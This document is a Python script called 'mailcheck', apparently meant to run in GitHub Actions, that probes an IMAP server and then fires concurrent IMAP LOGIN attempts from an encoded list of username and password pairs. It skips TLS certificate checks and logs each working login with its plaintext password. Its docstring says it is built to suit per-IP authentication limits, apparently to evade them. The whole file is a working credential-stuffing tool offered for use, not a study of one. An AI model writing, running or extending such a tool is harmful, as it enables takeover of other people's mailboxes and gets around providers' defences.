#!/usr/bin/env python3
"""mailcheck: probe TCP + IMAP LOGIN batch runner (fresh-IP auth bucket friendly)."""
import base64, gzip, json, os, socket, ssl, sys, threading, time, queue

def probe():
    host = os.environ["HOST"]; port = int(os.environ.get("PORT", "993"))
    sn = os.environ.get("SERVERNAME", "")
    t0 = time.time(); up = 0; note = ""
    try:
        s = socket.create_connection((host, port), timeout=8)
        s.settimeout(8)
        data = b""
        if port == 993:
            try:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
                ss = ctx.wrap_socket(s, server_hostname=sn if sn else None)
                ss.settimeout(8)
                data = ss.recv(200)
                ss.close()
            except Exception as e:
                note = "tls_err:" + type(e).__name__ + ":" + str(e)[:50]
        if not data:
            try:
                data = s.recv(200)
            except Exception as e:
                if not note: note = "greet_err:" + type(e).__name__
        if data:
            up = 1; note = "greet:" + data[:70].decode("latin1", "replace").strip()
        s.close()
    except Exception as e:
        note = note or ("conn_err:" + type(e).__name__ + ":" + str(e)[:60])
    print("PROBE " + json.dumps({"host": host, "port": port, "up": up, "note": note, "dt": round(time.time() - t0, 2)}), flush=True)
    with open(os.environ["GITHUB_OUTPUT"], "a") as f:
        f.write(f"up={up}\n")

def load_pairs():
    b = os.environ["PAIRS_GZ_B64"].strip()
    raw = base64.b64decode(b)
    try: raw = gzip.decompress(raw)
    except Exception: pass
    out = []
    for line in raw.decode("utf-8", "replace").splitlines():
        if not line.strip(): continue
        p = line.split("\t")
        if len(p) >= 2: out.append((p[0], p[1], p[2] if len(p) > 2 else ""))
    return out

def q(s):
    return '"' + s.replace("\\", "\\\\").replace('"', '\\"') + '"'

def login_once(host, port, servername, user, pw, timeout):
    t0 = time.time(); stage = "conn"
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        s = socket.create_connection((host, port), timeout=timeout)
        ss = ctx.wrap_socket(s, server_hostname=servername if servername else None)
        ss.settimeout(timeout)
        f = ss.makefile("rb")
        greet = f.readline()
        if not greet.startswith(b"* OK") and not greet.startswith(b"* PREAUTH"):
            return {"ok": False, "stage": "greet", "tagline": greet.decode("latin1", "replace").strip()[:120], "dt": round(time.time() - t0, 2)}
        stage = "login"
        ss.sendall(("a2 LOGIN " + q(user) + " " + q(pw) + "\r\n").encode())
        tagline = ""; resp = ""
        while True:
            line = f.readline()
            if not line: break
            resp = line.decode("latin1", "replace").strip()[:160]
            if line.startswith(b"a2 "):
                tagline = resp; break
        ok = tagline.startswith("a2 OK")
        return {"ok": ok, "stage": "done", "tagline": tagline[:160], "dt": round(time.time() - t0, 2)}
    except Exception as e:
        return {"ok": False, "stage": stage, "err": type(e).__name__ + ":" + str(e)[:80], "dt": round(time.time() - t0, 2)}

def run():
    host = os.environ["HOST"]; port = int(os.environ.get("PORT", "993")); sn = os.environ.get("SERVERNAME", "")
    conc = int(os.environ.get("CONCURRENCY", "16")); timeout = float(os.environ.get("TIMEOUT", "45"))
    tag = os.environ.get("TAG", "r44"); stop_on_ok = os.environ.get("STOP_ON_OK", "1") == "1"
    pairs = load_pairs()
    print(f"PAIRS {len(pairs)} conc={conc} timeout={timeout} host={host}:{port} sni={sn}", flush=True)
    qq = queue.Queue()
    for i, p in enumerate(pairs): qq.put((i, p))
    stop = threading.Event(); results = []; lock = threading.Lock(); t0 = time.time(); done = [0]; wins = []
    def worker():
        while not stop.is_set():
            try: i, (u, pw, t) = qq.get_nowait()
            except queue.Empty: return
            r = login_once(host, port, sn, u, pw, timeout)
            rec = {"i": i, "u": u, "tag": t, "ok": r["ok"], "dt": r["dt"], "stage": r["stage"],
                   "tagline": r.get("tagline", ""), "err": r.get("err", "")}
            with lock:
                done[0] += 1; results.append(rec)
                if r["ok"]:
                    wins.append({"i": i, "u": u, "pw": pw, "tag": t})
                    print("SUCCESS " + json.dumps({"i": i, "u": u, "pw": pw, "tag": t}), flush=True)
                    if stop_on_ok: stop.set()
                if done[0] % 16 == 0 or done[0] == len(pairs):
                    print(f"PROGRESS {done[0]}/{len(pairs)} ok={len(wins)} dt={time.time() - t0:.1f}s", flush=True)
    ths = [threading.Thread(target=worker, daemon=True) for _ in range(conc)]
    [t.start() for t in ths]; [t.join() for t in ths]
    print("SUMMARY " + json.dumps({"tag": tag, "tried": done[0], "wins": wins, "elapsed": round(time.time() - t0, 1), "last": results[-3:]}), flush=True)
    print("ALLRES " + json.dumps([{k: r[k] for k in ("i", "u", "tag", "ok", "dt", "stage")} for r in results]), flush=True)

if __name__ == "__main__":
    if sys.argv[1] == "probe": probe()
    else: run()
